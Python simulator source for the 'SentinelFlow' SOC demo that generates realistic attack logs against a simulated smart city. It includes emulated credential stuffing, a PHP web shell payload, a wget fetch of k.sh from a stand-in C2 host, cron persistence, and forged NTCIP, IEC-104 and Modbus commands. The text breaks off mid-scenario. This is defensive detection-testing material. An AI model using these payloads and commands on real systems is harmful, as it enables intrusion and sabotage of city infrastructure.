"""
SentinelFlow - realistic, log-driven attack on the simulated smart city.

Unlike city_attack_simulator.py (which sends ready-made alerts), this script
never tells the backend "this is an attack". It produces RAW LOGS, the way
real city systems write them (syslog from the municipal server, nginx access
log, firewall, SSH, auditd, CCTV video management, traffic signal controller
NTCIP, water SCADA Modbus, IoT MQTT broker and sensors), and ships them like
a log forwarder to POST /city/simulation/logs. The backend parses every line
and its detection rules (backend/city/city_log_pipeline.py) decide on their
own what is suspicious; the city correlation engine then builds incidents.

What is real here:
  * A small "Municipal Citizen Portal" (IT-001's web front end) runs inside
    this script on 127.0.0.1. Citizens and the attacker send it REAL HTTP
    requests (wordlist scan, credential stuffing, web shell upload). The
    portal writes nginx-style access logs from the requests it really got.
    It sits behind the city's reverse proxy, so it logs the client address
    from X-Forwarded-For, exactly like nginx with real_ip.
    The web shell is emulated: nothing is ever executed on your machine.
  * The attacker also tries to log in to the SentinelFlow SOC console itself
    with wrong passwords (real requests to /auth/login), so the SOC Dashboard
    sees genuine failed logins and its own brute force detection.
  * Everything else (traffic controllers, cameras, PLC, sensors) cannot run
    on a laptop, so their logs are generated in their real formats.

All traffic stays on this computer (127.0.0.1). Attacker / city addresses
in the logs are from documentation ranges (203.0.113.0/24, 198.51.100.0/24)
and private 10.x addresses of the simulated city.

Run (backend must be running with SIMULATION_ENABLED=true):

    python simulator/city_log_attack.py                 # menu
    python simulator/city_log_attack.py --scenario full --speed 2
    python simulator/city_log_attack.py --scenario domino     # 5-step demo story
    python simulator/city_log_attack.py --scenario baseline
    python simulator/city_log_attack.py --scenario fault

Log files written while it runs: simulator/lab_logs/<host>.log
"""

import argparse
import os
import queue
import random
import socket
import sys
import threading
import time
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlparse

import requests


ROOT = Path(__file__).resolve().parents[1]
LOG_DIR = Path(__file__).resolve().parent / "lab_logs"

ATTACKER_IP = "203.0.113.45"          # internet attacker (TEST-NET-3)
C2_IP = "203.0.113.77"                # attacker command and control
CORE_IP = "10.20.0.10"                # muni-core-01 (IT-001)
JUMP_HOST = "10.20.0.5"
TRF_CENTER_IP = "10.30.0.10"
CITIZEN_IPS = [f"198.51.100.{n}" for n in (12, 23, 37, 41, 58, 64, 72, 89, 101, 140)]
CAMERAS = ["CAM-JCT-12", "CAM-JCT-14", "CAM-PARK-03", "CAM-SQ-01", "CAM-SQ-02",
           "CAM-BUS-07", "CAM-SCH-02"]

MONTHS = ["Jan", "Feb", "Mar", "Apr", "May", "Jun",
          "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"]


# ----------------------------------------------------------------------
# terminal output
# ----------------------------------------------------------------------

if os.name == "nt":
    os.system("")  # enable ANSI colours in Windows terminals

C = {
    "dim": "\033[90m", "red": "\033[91m", "green": "\033[92m",
    "yellow": "\033[93m", "blue": "\033[94m", "magenta": "\033[95m",
    "cyan": "\033[96m", "bold": "\033[1m", "end": "\033[0m",
}

print_lock = threading.Lock()


def out(text, colour=None):
    with print_lock:
        if colour:
            print(C[colour] + text + C["end"], flush=True)
        else:
            print(text, flush=True)


# ----------------------------------------------------------------------
# log writing (one file per host) + forwarder queue
# ----------------------------------------------------------------------

class LogBook:

    def __init__(self, show_lines=True):
        LOG_DIR.mkdir(parents=True, exist_ok=True)
        self.queue = queue.Queue()
        self.lock = threading.Lock()
        self.pids = {}
        self.show_lines = show_lines
        self.count = 0
        for old in LOG_DIR.glob("*.log"):
            try:
                old.unlink()
            except OSError:
                pass

    def write(self, host, prog, msg, pid=True, pri=134):
        t = datetime.now()
        stamp = f"{MONTHS[t.month - 1]} {t.day:>2} {t:%H:%M:%S}"
        tag = prog
        if pid:
            key = (host, prog)
            if key not in self.pids:
                self.pids[key] = random.randint(400, 32000)
            tag = f"{prog}[{self.pids[key]}]"
        line = f"<{pri}>{stamp} {host} {tag}: {msg}"
        with self.lock:
            with open(LOG_DIR / f"{host}.log", "a", encoding="utf-8", newline="\n") as f:
                f.write(line + "\n")
            self.count += 1
        self.queue.put(line)
        if self.show_lines:
            out("  " + line, "dim")


class Forwarder(threading.Thread):
    """Ships raw lines to the backend in small batches (like Filebeat)."""

    def __init__(self, book, api, key, speed):
        super().__init__(daemon=True)
        self.book = book
        self.url = api.rstrip("/") + "/city/simulation/logs"
        self.headers = {"X-Simulation-Key": key}
        self.interval = max(0.2, 0.8 / speed)
        self.stop = threading.Event()
        self.detections = []
        self.errors = 0

    def flush(self):
        lines = []
        while True:
            try:
                lines.append(self.book.queue.get_nowait())
            except queue.Empty:
                break
        if not lines:
            return
        try:
            r = requests.post(self.url, json={"lines": lines},
                              headers=self.headers, timeout=10)
            r.raise_for_status()
        except requests.RequestException as error:
            self.errors += 1
            out(f"[forwarder] could not ship {len(lines)} lines: {error}", "red")
            return
        for d in r.json().get("detections", []):
            self.detections.append(d)
            show_detection(d)

    def run(self):
        while not self.stop.is_set():
            self.flush()
            self.stop.wait(self.interval)
        self.flush()


def show_detection(d):
    colour = "red" if d["risk_level"] in ("CRITICAL", "HIGH") else "yellow"
    inc = (d.get("incident_id") or "-")[:8]
    out("", None)
    out(f"  >>> SENTINELFLOW DETECTED [{d['rule']}] {d['risk_level']} "
        f"risk {d['risk_score']}  asset {d['asset_id']}  incident {inc}", colour)
    out(f"      {d['title']}", colour)
    if d.get("mitre"):
        out(f"      MITRE: {d['mitre']}   event: {d['event_type']}", colour)
    if d.get("recommendation"):
        rec = d["recommendation"]
        if isinstance(rec, dict):
            rec = rec.get("action") or rec.get("recommended_action") or rec
        out(f"      Recommendation: {rec}", colour)
    out("", None)


# ----------------------------------------------------------------------
# REAL service: Municipal Citizen Portal (IT-001 web front end)
# ----------------------------------------------------------------------

PORTAL_USERS = {"clerk.levi": "Winter2026!", "admin.portal": "x9$Lk!e0-Qm2"}


class PortalHandler(BaseHTTPRequestHandler):

    server_version = "nginx/1.24.0"
    sys_version = ""

    def log_message(self, *args):
        pass  # we write our own nginx-format log below

    def client_ip(self):
        # behind the city reverse proxy: trust X-Forwarded-For from it
        real = self.client_address[0]
        xff = self.headers.get("X-Forwarded-For")
        if real.startswith("127.") and xff:
            return xff.split(",")[0].strip()
        return real

    def access_log(self, status, size):
        t = datetime.now().astimezone()
        stamp = f"{t.day:02d}/{MONTHS[t.month - 1]}/{t:%Y:%H:%M:%S %z}"
        ua = self.headers.get("User-Agent", "-")
        ref = self.headers.get("Referer", "-")
        self.server.book.write(
            "muni-core-01", "nginx",
            f'{self.client_ip()} - - [{stamp}] "{self.command} {self.path} '
            f'HTTP/1.1" {status} {size} "{ref}" "{ua}"', pid=False, pri=190)

    def reply(self, status, body=b"", headers=None):
        self.send_response(status)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        for k, v in (headers or {}).items():
            self.send_header(k, v)
        self.end_headers()
        if body:
            self.wfile.write(body)
        self.access_log(status, len(body))

    def session_ok(self):
        return "session=" in (self.headers.get("Cookie") or "")

    def do_GET(self):
        url = urlparse(self.path)
        p = url.path
        pages = {"/", "/services", "/payments", "/parking", "/contact",
                 "/news", "/login", "/static/app.js", "/static/site.css"}
        if p in pages:
            return self.reply(200, b"<html><body>Municipal Portal</body></html>")
        if p.startswith("/admin"):
            return self.reply(200 if self.session_ok() else 403, b"admin")
        if p.startswith("/uploads/") and p[len("/uploads/"):] in self.server.uploads:
            cmd = parse_qs(url.query).get("cmd", [""])[0]
            # EMULATED web shell: the command is only written to the
            # simulated server's audit log, never executed here.
            fake = {"id": "uid=33(www-data) gid=33(www-data) groups=33(www-data)",
                    "whoami": "www-data", "hostname": "muni-core-01"}
            self.server.book.write(
                "muni-core-01", "audit",
                f'type=EXECVE msg=audit({time.time():.3f}:{random.randint(1000, 9999)}): '
                f'uid=www-data exe=/bin/sh cmd="{cmd}" addr={self.client_ip()}',
                pid=False, pri=85)
            return self.reply(200, fake.get(cmd, "").encode())
        return self.reply(404, b"Not Found")

    def do_POST(self):
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length) if length else b""
        p = urlparse(self.path).path
        if p == "/login":
            form = parse_qs(body.decode("utf-8", "ignore"))
            user = form.get("username", [""])[0]
            pw = form.get("password", [""])[0]
            if PORTAL_USERS.get(user) == pw:
                self.server.book.write(
                    "muni-core-01", "portal-auth",
                    f"login ok user={user} src={self.client_ip()}")
                return self.reply(302, b"", {"Location": "/services",
                                             "Set-Cookie": "session=" + os.urandom(8).hex()})
            self.server.book.write(
                "muni-core-01", "portal-auth",
                f"login failed user={user} src={self.client_ip()}")
            return self.reply(401, b"Invalid credentials")
        if p == "/upload":
            if not self.session_ok():
                return self.reply(403, b"Forbidden")
            name = self.headers.get("X-File-Name", "upload.bin")
            self.server.uploads.add(name)
            return self.reply(201, b"Uploaded")
        return self.reply(404, b"Not Found")


def start_portal(book, port):
    for candidate in (port, 0):
        try:
            server = ThreadingHTTPServer(("127.0.0.1", candidate), PortalHandler)
            break
        except OSError:
            continue
    server.book = book
    server.uploads = set()
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server, f"http://127.0.0.1:{server.server_address[1]}"


# ----------------------------------------------------------------------
# REAL service: junction camera web interface (CAM-002, cam-jct-12)
# ----------------------------------------------------------------------

CAMERA_USERS = {"admin": "admin"}   # factory default never changed


class CameraHandler(BaseHTTPRequestHandler):

    server_version = "Boa/0.94.14rc21"
    sys_version = ""

    def log_message(self, *args):
        pass

    def client_ip(self):
        real = self.client_address[0]
        xff = self.headers.get("X-Forwarded-For")
        if real.startswith("127.") and xff:
            return xff.split(",")[0].strip()
        return real

    def reply(self, status, body=b""):
        self.send_response(status)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        length = int(self.headers.get("Content-Length") or 0)
        form = parse_qs(self.rfile.read(length).decode("utf-8", "ignore")) if length else {}
        user = form.get("user", [""])[0]
        pw = form.get("pass", [""])[0]
        ok = CAMERA_USERS.get(user) == pw
        self.server.book.write(
            "cam-jct-12", "httpd",
            f"web login user={user} src={self.client_ip()} result={'ok' if ok else 'fail'} "
            f"uri=/cgi-bin/login.cgi", pri=134)
        self.reply(200 if ok else 401, b"OK" if ok else b"Unauthorized")


def start_camera(book):
    server = ThreadingHTTPServer(("127.0.0.1", 0), CameraHandler)
    server.book = book
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server, f"http://127.0.0.1:{server.server_address[1]}"


# ----------------------------------------------------------------------
# simulated city devices: normal background noise
# ----------------------------------------------------------------------

class CityNoise(threading.Thread):

    def __init__(self, book, portal_url, speed, stop):
        super().__init__(daemon=True)
        self.book = book
        self.portal = portal_url
        self.speed = speed
        self.stop = stop
        self.sensor_ok = True
        self.junction_dark = False   # set when the substation feeding it is cut
        self.http = requests.Session()

    def fw(self, src, dst, dpt, proto="TCP", action="ACCEPT", host="muni-core-01"):
        spt = random.randint(32768, 60999)
        self.book.write(host, "kernel",
                        f"[FW-{action}] IN=eth1 OUT=eth0 SRC={src} DST={dst} LEN=60 "
                        f"TTL=63 PROTO={proto} SPT={spt} DPT={dpt} ACTION={action}",
                        pid=False, pri=4)

    def citizen_request(self):
        ip = random.choice(CITIZEN_IPS)
        path = random.choice(["/", "/services", "/payments", "/parking", "/news",
                              "/static/app.js", "/static/site.css", "/favicon.ico"])
        try:
            self.http.get(self.portal + path, timeout=3, headers={
                "X-Forwarded-For": ip,
                "User-Agent": random.choice([
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0",
                    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1) Safari/604.1",
                    "Mozilla/5.0 (Linux; Android 15) Chrome/131.0 Mobile"])})
        except requests.RequestException:
            pass

    def tick(self):
        r = random.random()
        b = self.book
        if r < 0.22:
            self.citizen_request()
        elif r < 0.32:
            cam = random.choice(CAMERAS[1:] if self.junction_dark else CAMERAS)
            b.write("cctv-vms-01", "vmsd",
                    f"stream ok camera={cam} fps={random.choice([25, 25, 24, 30])} "
                    f"bitrate={random.randint(3800, 4300)}kbps viewers={random.randint(0, 3)}")
        elif r < 0.40 and not self.junction_dark:
            b.write("jct-ctrl-12", "tscd",
                    f"cycle complete plan=3 cycle=90s phases=8 "
                    f"occupancy={random.randint(18, 46)}% ped_calls={random.randint(0, 4)}")
        elif r < 0.45 and not self.junction_dark:
            b.write("jct-ctrl-12", "tscd",
                    f"NTCIP GET src={TRF_CENTER_IP} community=atms-ro "
                    f"oid=1.3.6.1.4.1.1206.4.2.1.1.4.1.4.{random.randint(1, 8)}")
        elif r < 0.54:
            b.write("scada-wtr-01", "modbusd",
                    f"fc=03 read holding registers unit=1 addr=40001 count=12 src=10.60.0.20")
        elif r < 0.60:
            b.write("scada-wtr-01", "plc",
                    f"tag=chlorine_dose value={random.uniform(1.1, 1.3):.2f}mg/L "
                    f"tag=flow value={random.randint(410, 470)}m3/h pressure={random.uniform(3.9, 4.3):.1f}bar")
        elif r < 0.70 and self.sensor_ok:
            b.write("env-sensor-07", "sensord",
                    f"pm25={random.uniform(8, 16):.1f} no2={random.randint(12, 24)} "
                    f"temp={random.uniform(12, 16):.1f}C battery={random.uniform(3.65, 3.75):.2f}V")
            b.write("iot-gw-01", "mosquitto",
                    "Received PUBLISH from env-sensor-07 (d0, q0, r0, m0, "
                    "'city/env/07/telemetry', ... (64 bytes))", pid=False)
        elif r < 0.76:
            dev = random.choice(["parking-11", "bin-204", "light-ctrl-3", "bus-stop-17"])
            b.write("iot-gw-01", "mosquitto",
                    f"Received PUBLISH from {dev} (d0, q1, r0, m{random.randint(1, 900)}, "
                    f"'city/{dev.split('-')[0]}/{dev}', ... ({random.randint(20, 90)} bytes))",
                    pid=False)
        elif r < 0.84:
            # normal network flows (DNS, NTP, updates, RTSP, Modbus from HMI)
            choice = random.choice([
                (CORE_IP, "10.20.0.2", 53, "UDP"),
                ("10.40.0.10", f"10.40.1.{random.randint(10, 20)}", 554, "TCP"),
                ("10.60.0.20", "10.60.0.10", 502, "TCP"),
                (CORE_IP, random.choice(["151.101.2.132", "140.82.112.4", "13.107.4.50",
                                         "91.189.91.82"]), 443, "TCP"),
                ("10.30.0.10", "10.30.1.12", 161, "UDP"),
                ("10.20.0.30", CORE_IP, 873, "TCP"),
            ])
            self.fw(*choice)
        elif r < 0.88:
            b.write("trf-center-01", "sshd",
                    f"Accepted publickey for opsadmin from {JUMP_HOST} port "
                    f"{random.randint(40000, 60000)} ssh2: ED25519 SHA256:q2Xh0")
        elif r < 0.92:
            ip = f"{random.choice([45, 61, 92, 185])}.{random.randint(1, 250)}." \
                 f"{random.randint(1, 250)}.{random.randint(1, 250)}"
            b.write("muni-core-01", "sshd",
                    f"Failed password for invalid user {random.choice(['admin', 'test', 'ubuntu', 'oracle'])} "
                    f"from {ip} port {random.randint(30000, 65000)} ssh2")
        elif r < 0.95:
            b.write("muni-core-01", "CRON",
                    "(root) CMD (/usr/local/bin/backup.sh --incremental)")
        else:
            b.write("cctv-vms-01", "vmsd",
                    f"operator login user=op.{random.choice(['dana', 'yossi', 'noa'])} "
                    f"from=10.40.0.20 console=VMS-OPS-1")

    def run(self):
        while not self.stop.is_set():
            self.tick()
            self.stop.wait(random.uniform(0.25, 0.7) / self.speed)


# ----------------------------------------------------------------------
# the attack
# ----------------------------------------------------------------------

class Scenario:

    def __init__(self, args, key):
        self.args = args
        self.api = args.api.rstrip("/")
        self.key = key
        self.speed = max(0.5, args.speed)
        self.stop = threading.Event()
        self.book = LogBook(show_lines=not args.quiet)
        self.portal, self.portal_url = start_portal(self.book, args.portal_port)
        self.camera, self.camera_url = start_camera(self.book)
        self.forwarder = Forwarder(self.book, self.api, key, self.speed)
        self.noise = CityNoise(self.book, self.portal_url, self.speed, self.stop)
        self.attacker = requests.Session()
        self.attacker.headers.update({"X-Forwarded-For": ATTACKER_IP})

    def wait(self, seconds):
        time.sleep(seconds / self.speed)

    def stage(self, title, detail=""):
        out("")
        out("=" * 72, "magenta")
        out(f"  ATTACKER  {title}", "magenta")
        if detail:
            out(f"            {detail}", "magenta")
        out("=" * 72, "magenta")

    def info(self, text):
        out("")
        out(f"### {text}", "cyan")

    # ---- setup ---------------------------------------------------------

    def check_backend(self):
        try:
            requests.get(self.api + "/", timeout=3).raise_for_status()
        except requests.RequestException:
            out(f"Backend not reachable at {self.api}. Start uvicorn first.", "red")
            sys.exit(1)
        r = requests.post(self.api + "/city/simulation/logs",
                          json={"lines": []}, headers={"X-Simulation-Key": self.key}, timeout=5)
        if r.status_code == 404:
            out("This backend has no /city/simulation/logs endpoint. "
                "Pull the latest code and restart uvicorn.", "red")
            sys.exit(1)
        if r.status_code in (401, 403):
            out(f"Backend refused the simulation key ({r.status_code}: {r.text}). "
                "Check SIMULATION_ENABLED=true and SIMULATION_API_KEY.", "red")
            sys.exit(1)

    def reset_city(self):
        if self.args.no_reset:
            return
        r = requests.post(self.api + "/city/simulation/logs/reset",
                          headers={"X-Simulation-Key": self.key}, timeout=5)
        if r.ok:
            out("Simulated city reset to a healthy state.", "green")

    def start(self):
        self.check_backend()
        self.reset_city()
        out(f"Municipal Citizen Portal (real HTTP service) listening on {self.portal_url}", "green")
        out(f"Raw logs: {LOG_DIR}", "green")
        self.forwarder.start()
        self.noise.start()

    def finish(self):
        self.stop.set()
        self.forwarder.stop.set()
        self.forwarder.join(timeout=10)
        self.portal.shutdown()
        self.camera.shutdown()
        dets = self.forwarder.detections
        out("")
        out("=" * 72, "green")
        out(f"  DONE. {self.book.count} raw log lines shipped, "
            f"{len(dets)} detections by SentinelFlow.", "green")
        incidents = {}
        for d in dets:
            incidents.setdefault(d.get("incident_id"), set()).add(d["asset_id"])
        for inc, assets in incidents.items():
            out(f"  incident {str(inc)[:8]}: {', '.join(sorted(assets))}", "green")
        out("  Open the dashboard (Recovery > Overview / Open incidents) to investigate,", "green")
        out("  contain and recover. Log feed: GET /city/simulation/logs", "green")
        out("=" * 72, "green")

    # ---- attack stages --------------------------------------------------

    def recon(self):
        self.stage("Stage 1  Reconnaissance",
                   f"wordlist scan of the city portal from {ATTACKER_IP} (real HTTP)")
        words = ["admin", "backup", ".git/config", ".env", "wp-login.php", "phpmyadmin",
                 "api/v1/users", "config.php", "server-status", "old", "test", "dev",
                 "upload", "uploads", "cgi-bin/", "login.php", "admin.php", "db.sql",
                 "backup.zip", "console", "actuator/health", "debug", "shell.php",
                 "manager/html", "includes/", "private/", "tmp/", "logs/"]
        ua = {"User-Agent": "gobuster/3.6"}
        for w in words:
            try:
                self.attacker.get(f"{self.portal_url}/{w}", headers=ua, timeout=3)
            except requests.RequestException:
                pass
            self.wait(0.25)

    def initial_access(self):
        self.stage("Stage 2  Initial access",
                   "credential stuffing against the portal login (real HTTP POSTs)")
        attempts = [("admin", "admin"), ("admin", "123456"), ("clerk.levi", "Summer2026!"),
                    ("clerk.levi", "Levi2026"), ("admin.portal", "Password1"),
                    ("info", "info123"), ("clerk.levi", "Winter2025!"),
                    ("admin.portal", "Admin@2026"), ("finance", "finance"),
                    ("clerk.levi", "Qwerty123"), ("admin", "P@ssw0rd"),
                    ("clerk.levi", "Winter2026!")]   # leaked password works
        ua = {"User-Agent": "python-requests/2.32"}
        for user, pw in attempts:
            try:
                self.attacker.post(f"{self.portal_url}/login",
                                   data={"username": user, "password": pw},
                                   headers=ua, timeout=3, allow_redirects=False)
            except requests.RequestException:
                pass
            self.wait(0.6)

    def soc_console_probe(self):
        if self.args.no_soc_login:
            return
        self.stage("Stage 2b  Probing the SOC console",
                   f"real failed logins to SentinelFlow {self.api}/auth/login")
        for user in ["admin", "soc_admin", "admin", "soc_admin", "admin", "soc_admin", "admin"]:
            try:
                r = requests.post(self.api + "/auth/login",
                                  json={"user_id": user, "password": "Winter2026!"},
                                  timeout=5)
                out(f"  POST /auth/login user={user} -> HTTP {r.status_code}", "yellow")
            except requests.RequestException as error:
                out(f"  /auth/login failed: {error}", "red")
            self.wait(0.5)
        out("  (these appear as real LOGIN_FAILED events in the SOC Dashboard)", "yellow")

    def execution(self):
        self.stage("Stage 3  Execution and persistence",
                   "upload a web shell with the stolen session, run commands")
        s = self.attacker
        r = s.post(f"{self.portal_url}/login",
                   data={"username": "clerk.levi", "password": "Winter2026!"},
                   timeout=3, allow_redirects=False)
        cookie = r.headers.get("Set-Cookie", "").split(";")[0]
        hdr = {"Cookie": cookie, "User-Agent": "Mozilla/5.0"}
        s.post(f"{self.portal_url}/upload", data=b"<?php system($_GET['cmd']); ?>",
               headers={**hdr, "X-File-Name": "invoice_2026.php"}, timeout=3)
        self.wait(1)
        for cmd in ["id", "whoami",
                    f"wget http://{C2_IP}/k.sh -O /tmp/.k.sh",
                    "chmod +x /tmp/.k.sh",
                    "crontab -l; echo '*/5 * * * * /tmp/.k.sh' | crontab -"]:
            try:
                s.get(f"{self.portal_url}/uploads/invoice_2026.php",
                      params={"cmd": cmd}, headers=hdr, timeout=3)
            except requests.RequestException:
                pass
            self.wait(0.8)

    def start_beacon(self):
        """Implant calls home every ~10s until the end of the run."""
        def beacon():
            while not self.stop.is_set():
                self.noise.fw(CORE_IP, C2_IP, 443)
                self.stop.wait(random.uniform(9.5, 10.5) / self.speed)
        threading.Thread(target=beacon, daemon=True).start()
        out("  [implant] /tmp/.k.sh started, calling home to "
            f"{C2_IP}:443 every ~10s", "magenta")

    def discovery(self):
        self.stage("Stage 4  Discovery",
                   f"internal scan from the compromised server {CORE_IP}")
        targets = ["10.30.0.10", "10.30.1.12", "10.40.0.10", "10.50.0.10",
                   "10.60.0.10", "10.20.0.30"]
        ports = [22, 445, 3389, 161, 502, 554]
        for dst in targets:
            for dpt in random.sample(ports, 4):
                action = "ACCEPT" if (dst, dpt) in {("10.30.0.10", 22), ("10.60.0.10", 502),
                                                    ("10.40.0.10", 554), ("10.40.0.10", 22)} \
                    else "DROP"
                self.noise.fw(CORE_IP, dst, dpt, action=action, host="fw-core-01")
                self.wait(0.12)

    def lateral(self):
        self.stage("Stage 5  Lateral movement",
                   "re-used admin credentials found on the server")
        b = self.book
        b.write("trf-center-01", "sshd",
                f"Failed password for opsadmin from {CORE_IP} port 51022 ssh2")
        self.wait(1)
        b.write("trf-center-01", "sshd",
                f"Accepted password for opsadmin from {CORE_IP} port 51034 ssh2")
        b.write("trf-center-01", "sshd",
                "pam_unix(sshd:session): session opened for user opsadmin(uid=1001) by (uid=0)")
        self.wait(1.5)
        b.write("cctv-vms-01", "vmsd",
                f"onvif login user=admin from={CORE_IP} result=success auth=digest")

    def impact(self):
        self.stage("Stage 6  Impact on several city systems in parallel",
                   "traffic signals, CCTV and water treatment at the same time")
        jobs = [self.hit_traffic, self.hit_cctv, self.hit_water]
        threads = [threading.Thread(target=j) for j in jobs]
        for t in threads:
            t.start()
        for t in threads:
            t.join()

    def hit_traffic(self):
        b = self.book
        self.wait(0.5)
        for oid, val in [("1.3.6.1.4.1.1206.4.2.1.1.2.1.7.2", 1),
                         ("1.3.6.1.4.1.1206.4.2.1.1.2.1.7.6", 1),
                         ("1.3.6.1.4.1.1206.4.2.1.4.14.0", 0)]:
            b.write("jct-ctrl-12", "tscd",
                    f"NTCIP SET src={TRF_CENTER_IP} community=private oid={oid} value={val}")
            self.wait(0.8)
        b.write("jct-ctrl-12", "tscd",
                "MMU conflict detected: conflicting greens phases 2+6 -> FAULT, "
                "intersection switched to all-red flash")

    def hit_cctv(self):
        b = self.book
        self.wait(1.0)
        b.write("cctv-vms-01", "vmsd",
                f"onvif SetRecordingConfiguration action=recording_disabled scope=all "
                f"user=admin from={CORE_IP}")
        self.wait(1.2)
        for cam in random.sample(CAMERAS, 5):
            b.write("cctv-vms-01", "vmsd",
                    f"stream lost camera={cam} reason=rtsp_teardown_by_server rtsp_session=0x{random.getrandbits(32):08x}")
            self.wait(0.4)

    def hit_water(self):
        b = self.book
        self.wait(1.6)
        b.write("scada-wtr-01", "modbusd",
                f"fc=06 write single register unit=1 addr=40021 value=980 src={CORE_IP}")
        self.wait(1.0)
        b.write("scada-wtr-01", "plc",
                "setpoint change tag=chlorine_dose old=1.20 new=9.80 max=4.00 unit=mg/L")
        self.wait(2.0)
        b.write("scada-wtr-01", "scada-hmi",
                "watchdog: PLC 10.60.0.10:502 unreachable for 3 polls, HMI in local manual mode")

    # ---- genuine fault ---------------------------------------------------

    def sensor_fault(self, background=True):
        """A real-world fault, not an attack: the environmental sensor's
        battery dies and it stops reporting."""
        def run():
            b = self.book
            if not background:
                self.info("Fault: environmental sensor env-sensor-07 battery is dying")
            for v in ("3.41", "3.29", "3.18"):
                b.write("env-sensor-07", "sensord", f"battery={v}V low, solar charge=0mA (overcast)")
                self.wait(2.5)
            self.noise.sensor_ok = False
            b.write("env-sensor-07", "sensord", "brown-out detected, PM2.5 module reset")
            self.wait(1.5)
            b.write("env-sensor-07", "sensord", "read timeout on PM2.5 sensor (I2C addr 0x40)")
            self.wait(2)
            b.write("env-sensor-07", "sensord", "read timeout on PM2.5 sensor (I2C addr 0x40)")
            self.wait(3)
            b.write("iot-gw-01", "mosquitto",
                    "Client env-sensor-07 has exceeded timeout, disconnecting.", pid=False)
        if background:
            threading.Thread(target=run, daemon=True).start()
        else:
            run()

    # ---- scenarios -------------------------------------------------------

    def run_full(self):
        self.start()
        try:
            self.info("Normal city activity (baseline). Nothing should be detected.")
            self.wait(15)
            self.recon()
            self.wait(5)
            self.initial_access()
            self.soc_console_probe()
            self.wait(4)
            self.execution()
            self.start_beacon()
            self.info("Meanwhile, an unrelated real fault starts on an IoT sensor")
            self.sensor_fault(background=True)
            self.wait(12)
            self.discovery()
            self.wait(6)
            self.lateral()
            self.wait(5)
            self.impact()
            self.info("Attack running. Implant keeps beaconing, city noise continues.")
            self.wait(30)
        except KeyboardInterrupt:
            out("Stopped by user", "yellow")
        finally:
            self.finish()

    def run_baseline(self, seconds=60):
        self.start()
        try:
            self.info(f"Normal city activity for {seconds}s. Expect zero detections.")
            self.wait(seconds)
        except KeyboardInterrupt:
            pass
        finally:
            self.finish()

    # ---- "domino": the city falls in five steps (short demo story) -------

    def narrate(self, n, title, line):
        out("")
        out("#" * 72, "magenta")
        out(f"  STEP {n}/5  {title}", "magenta")
        out(f"  {line}", "magenta")
        out("#" * 72, "magenta")

    def run_domino(self):
        self.start()
        b = self.book
        try:
            self.info("The city is running normally. SentinelFlow is reading its raw logs.")
            self.wait(8)

            # 1. the camera: front door left open
            self.narrate(1, "THE CAMERA (front door)",
                         f"Attacker {ATTACKER_IP} logs in to the Main St junction camera with admin/admin")
            cam = requests.Session()
            cam.headers.update({"X-Forwarded-For": ATTACKER_IP, "User-Agent": "Mozilla/5.0"})
            for pw in ("12345", "123456", "admin"):
                try:
                    cam.post(f"{self.camera_url}/cgi-bin/login.cgi",
                             data={"user": "admin", "pass": pw}, timeout=3)
                except requests.RequestException:
                    pass
                self.wait(1.2)
            out(f"  real HTTP login to the camera web UI ({self.camera_url}): admin/admin accepted",
                "yellow")
            self.wait(7)

            # 2. the network: from the camera to the heart of the city
            self.narrate(2, "THE NETWORK (the corridor)",
                         "From the camera he reaches the municipal core server")
            self.noise.fw("10.40.1.12", CORE_IP, 22, host="fw-core-01")
            self.wait(0.8)
            b.write("muni-core-01", "sshd",
                    "Failed password for root from 10.40.1.12 port 40112 ssh2")
            self.wait(1.2)
            b.write("muni-core-01", "sshd",
                    "Accepted password for svc_backup from 10.40.1.12 port 40118 ssh2")
            self.wait(8)

            # 3. traffic lights: chaos
            self.narrate(3, "THE TRAFFIC LIGHTS (chaos)",
                         "Green in every direction at the Main St / Herzl junction")
            b.write("muni-core-01", "audit",
                    f'type=EXECVE msg=audit({time.time():.3f}:4101): uid=svc_backup exe=/usr/bin/snmpset '
                    f'cmd="snmpset -v2c -c private 10.30.1.12 1.3.6.1.4.1.1206.4.2.1.1.2.1.7 i 1"',
                    pid=False, pri=85)
            self.wait(0.8)
            for ph in (2, 4, 6, 8):
                b.write("jct-ctrl-12", "tscd",
                        f"NTCIP SET src={CORE_IP} community=private "
                        f"oid=1.3.6.1.4.1.1206.4.2.1.1.2.1.7.{ph} value=1 (phase {ph} green)")
                self.wait(0.4)
            b.write("jct-ctrl-12", "tscd",
                    "MMU conflict detected: conflicting greens phases 2+4+6+8 -> FAULT, "
                    "intersection switched to all-red flash")
            out("  the junction's safety monitor caught the all-green and switched to flashing red",
                "yellow")
            self.wait(8)

            # 4. power: darkness, one attack drags the next
            self.narrate(4, "THE POWER (darkness)",
                         "He opens a breaker at the west district substation: the junction goes dark")
            b.write("muni-core-01", "audit",
                    f'type=EXECVE msg=audit({time.time():.3f}:4188): uid=svc_backup '
                    f'exe=/usr/local/bin/iec104-client cmd="iec104-client 10.70.0.10 --ioa 4012 --open"',
                    pid=False, pri=85)
            self.wait(0.8)
            b.write("sub-west-03", "iec104",
                    f"command type=C_SC_NA_1 cot=act ioa=4012 object=CB-12 value=OPEN src={CORE_IP}")
            self.wait(0.6)
            b.write("sub-west-03", "rtu",
                    "breaker CB-12 state=OPEN feeder=F3 de-energized load=0.0MW (was 6.4MW)")
            self.wait(1.0)
            self.noise.junction_dark = True
            b.write("jct-ctrl-12", "tscd", "mains power lost, running on UPS (4 min)")
            self.wait(1.0)
            b.write("cctv-vms-01", "vmsd",
                    "stream lost camera=CAM-JCT-12 reason=no_response rtsp_session=0x1f00a2c4")
            self.wait(1.0)
            b.write("jct-ctrl-12", "tscd", "UPS battery exhausted, controller shutting down")
            out("  signals and camera at the junction depend on this substation: they go dark too",
                "yellow")
            self.wait(7)

            # 5. water: now it endangers lives
            self.narrate(5, "THE WATER (danger to residents)",
                         "He changes the chlorine level at the water treatment plant")
            b.write("muni-core-01", "audit",
